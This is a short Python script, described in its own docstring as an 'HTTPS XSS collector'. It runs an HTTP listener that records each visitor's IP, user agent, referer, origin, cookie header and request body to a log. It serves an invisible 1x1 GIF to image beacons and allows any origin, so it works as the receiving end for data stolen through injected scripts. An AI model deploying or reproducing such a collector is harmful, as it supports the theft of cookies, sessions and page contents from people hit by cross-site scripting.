#!/usr/bin/env python3
"""HTTPS XSS collector: logs every hit to xss_hits.log; spills big bodies to files;
serves a 1x1 GIF for image-ish paths so image beacons render invisibly.
Run behind nginx 443 with a Let's Encrypt cert for <ip>.sslip.io.
"""
import http.server, socketserver, datetime, os, json

LOG = os.environ.get("XSS_LOG", "/root/cases/xss_hits.log")
SPILL = os.environ.get("XSS_SPILL", "/root/cases/xss_hits")
PORT = int(os.environ.get("XSS_PORT", "8899"))
os.makedirs(os.path.dirname(LOG), exist_ok=True)

GIF = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!"
       b"\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")


class H(http.server.BaseHTTPRequestHandler):
    def _log(self):
        try:
            n = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(n) if n else b""
        except Exception:
            body = b""
        ts = datetime.datetime.utcnow().isoformat()
        rec = {
            "ts": ts, "ip": self.client_address[0], "method": self.command, "path": self.path,
            "ua": self.headers.get("User-Agent", ""), "referer": self.headers.get("Referer", ""),
            "origin": self.headers.get("Origin", ""), "cookie": self.headers.get("Cookie", ""),
            "len": len(body), "body": body.decode("utf-8", "replace")[:100000],
        }
        if len(body) > 100000:
            os.makedirs(SPILL, exist_ok=True)
            fp = os.path.join(SPILL, ts.replace(":", "-") + ".bin")
            open(fp, "wb").write(body)
            rec["body_file"] = fp
            rec["body"] = body.decode("utf-8", "replace")[:2000]
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        self.send_response(200)
        p = self.path.lower()
        if any(x in p for x in ("beacon", ".gif", ".png", ".jpg", ".jpeg")):
            self.send_header("Content-Type", "image/gif")
            self.send_header("Content-Length", str(len(GIF)))
            self.end_headers()
            self.wfile.write(GIF)
            return
        self.send_header("Content-Type", "text/plain")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"ok")

    do_GET = do_POST = do_PUT = do_OPTIONS = _log

    def log_message(self, *a):
        pass


class S(socketserver.ThreadingTCPServer):
    allow_reuse_address = True


if __name__ == "__main__":
    with S(("127.0.0.1", PORT), H) as srv:
        srv.serve_forever()
